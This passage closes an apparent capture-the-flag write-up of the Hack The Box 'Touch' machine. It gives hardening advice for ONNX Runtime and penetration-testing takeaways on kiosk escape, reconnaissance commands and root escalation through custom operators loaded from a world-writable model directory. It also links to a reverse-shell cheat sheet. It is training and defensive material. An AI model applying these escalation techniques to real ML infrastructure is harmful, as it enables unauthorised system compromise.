6. **API authentication:** The ONNX Runtime API should require authentication and authorization. Only authorized users/services should be able to load models or trigger inference.

7. **Network isolation:** ML inference services should not be directly accessible from user-facing networks. Use an API gateway with authentication, rate limiting, and input validation.

8. **Monitoring and alerting:** Monitor for unusual process creation (spawned shells), network connections (reverse shells), and file system changes (new models) from the ONNX Runtime process.

9. **Container isolation:** Run ONNX Runtime in a container with:
   - Read-only filesystem (`--read-only`)
   - No new privileges (`--security-opt=no-new-privileges`)
   - Dropped capabilities (`--cap-drop=ALL`)
   - Resource limits (`--memory`, `--cpus`)
   - Non-root user (`--user`)

---

## Key Takeaways

### For OSCP and Real-World Pentesting

1. **Kiosk Escape is a Core Skill:** Kiosk escape appears in HTB machines (Touch, Bankrobber), OSCP-like environments, and real-world physical penetration tests. The core principle is universal: any path from a restricted application to a system-level component (file picker, print dialog, help viewer, error handler, accessibility feature) breaks the entire kiosk model. Practice identifying these paths — they exist in almost every kiosk implementation.

2. **ML/AI Infrastructure is an Emerging Attack Surface:** As organizations deploy more machine learning models in production, ML infrastructure becomes an increasingly important attack surface. ONNX Runtime, TensorFlow Serving, TorchServe, and similar platforms often run with elevated privileges and accept user-controlled data (models, inference inputs). The pattern of "deserialize user-controlled data → code execution" is the same as classic deserialization attacks, just in a new context.

3. **Process Enumeration is Non-Negotiable:** Always run `ps aux | grep root` and `ss -tlnp` / `netstat -tlnp` after gaining initial access. Services running as root that accept user input are the highest-value privilege escalation targets. On Touch, the ONNX Runtime server running as root was the golden ticket.

4. **Internal Services Change the Game:** The nmap scan from outside showed port 8080 as a generic HTTP service. Only after gaining shell access and running `netstat -tlnp` did we confirm it was ONNX Runtime running as root. Always enumerate internal services — they often have weaker security controls than external-facing services because developers assume they're not reachable.

5. **Custom Operator / Plugin Loading = Code Execution:** This pattern repeats across technologies: ONNX custom operators, Python pickle, Java deserialization, WordPress plugins, Jenkins plugins, Elasticsearch scripts, Redis modules. Whenever a service loads user-controlled code/plugins/operators, it's a potential code execution vector.

6. **World-Writable Directories Are Red Flags:** The `/opt/models/` directory being world-writable was the enabler for this attack. Always check directory permissions: `ls -la` on any directory associated with a root-owned service. If it's writable, you likely have a path to escalation.

7. **Shell Stabilization Matters:** A stable shell with proper PTY, terminal type, and dimensions makes the difference between a frustrating, error-prone experience and efficient post-exploitation. Always stabilize your shell immediately after obtaining it.

---

## References

- **ONNX Official Website:** https://onnx.ai/
- **ONNX Runtime Documentation:** https://onnxruntime.ai/docs/
- **ONNX Custom Operators Guide:** https://onnxruntime.ai/docs/reference/operators/add-custom-op.html
- **GTFOBins (Linux privilege escalation):** https://gtfobins.github.io/
- **LinPEAS (Linux enumeration):** https://github.com/peass-ng/PEASS-ng
- **HackTricks — Kiosk Escape:** https://book.hacktricks.wiki/en/hardware-physical-access/escaping-from-gui-applications.html
- **HackTricks — Linux Privilege Escalation:** https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- **OWASP — Machine Learning Security:** https://owasp.org/www-project-machine-learning-security-top-10/
- **Hack The Box — Touch Machine:** https://app.hackthebox.com/machines/Touch
- **PayloadsAllTheThings — Reverse Shells:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md
- **CWE-269 — Improper Privilege Management:** https://cwe.mitre.org/data/definitions/269.html
- **CWE-502 — Deserialization of Untrusted Data:** https://cwe.mitre.org/data/definitions/502.html
